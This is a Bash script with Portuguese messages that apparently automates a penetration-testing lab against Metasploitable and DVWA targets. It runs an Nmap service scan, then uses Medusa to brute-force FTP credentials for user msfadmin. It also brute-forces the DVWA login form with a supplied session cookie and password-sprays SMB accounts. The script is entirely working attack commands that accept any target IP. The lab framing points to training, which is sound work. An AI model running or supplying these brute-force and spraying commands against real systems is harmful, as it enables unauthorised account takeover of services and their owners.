#!/usr/bin/env bash
set -euo pipefail

if [ "$#" -lt 3 ]; then
  echo "Uso: $0 <IP_ALVO> <PHPSESSID_DVWA> <CAMINHO_DVWA>"
  echo "Exemplo: $0 192.168.56.102 abc123def456 /dvwa/vulnerabilities/brute/"
  exit 1
fi

TARGET_IP="$1"
PHPSESSID="$2"
DVWA_DIR="$3"

mkdir -p logs

echo "[1/4] Reconhecimento Nmap em ${TARGET_IP}..."
nmap -sV -p 21,80,139,445 "${TARGET_IP}" | tee logs/01_nmap.txt

echo "[2/4] Cenário 1 - Força bruta FTP..."
medusa -h "${TARGET_IP}" -u msfadmin -P wordlists/senhas.txt -M ftp -t 4 | tee logs/02_ftp.txt

echo "[3/4] Cenário 2 - Formulário Web (DVWA)..."
medusa -h "${TARGET_IP}" \
  -u admin \
  -P wordlists/senhas.txt \
  -M http \
  -m "DIR:${DVWA_DIR}" \
  -m 'FORM:username=^USER^&password=^PASS^&Login=Login' \
  -m 'DENY-SIGNAL:Username and/or password incorrect.' \
  -m "COOKIE:PHPSESSID=${PHPSESSID}; security=low" \
  -t 4 | tee logs/03_dvwa.txt

echo "[4/4] Cenário 3 - Password Spraying SMB..."
medusa -h "${TARGET_IP}" -U wordlists/usuarios.txt -p service -M smbnt -t 2 | tee logs/04_smb.txt

echo "Concluído. Logs salvos em ./logs/"
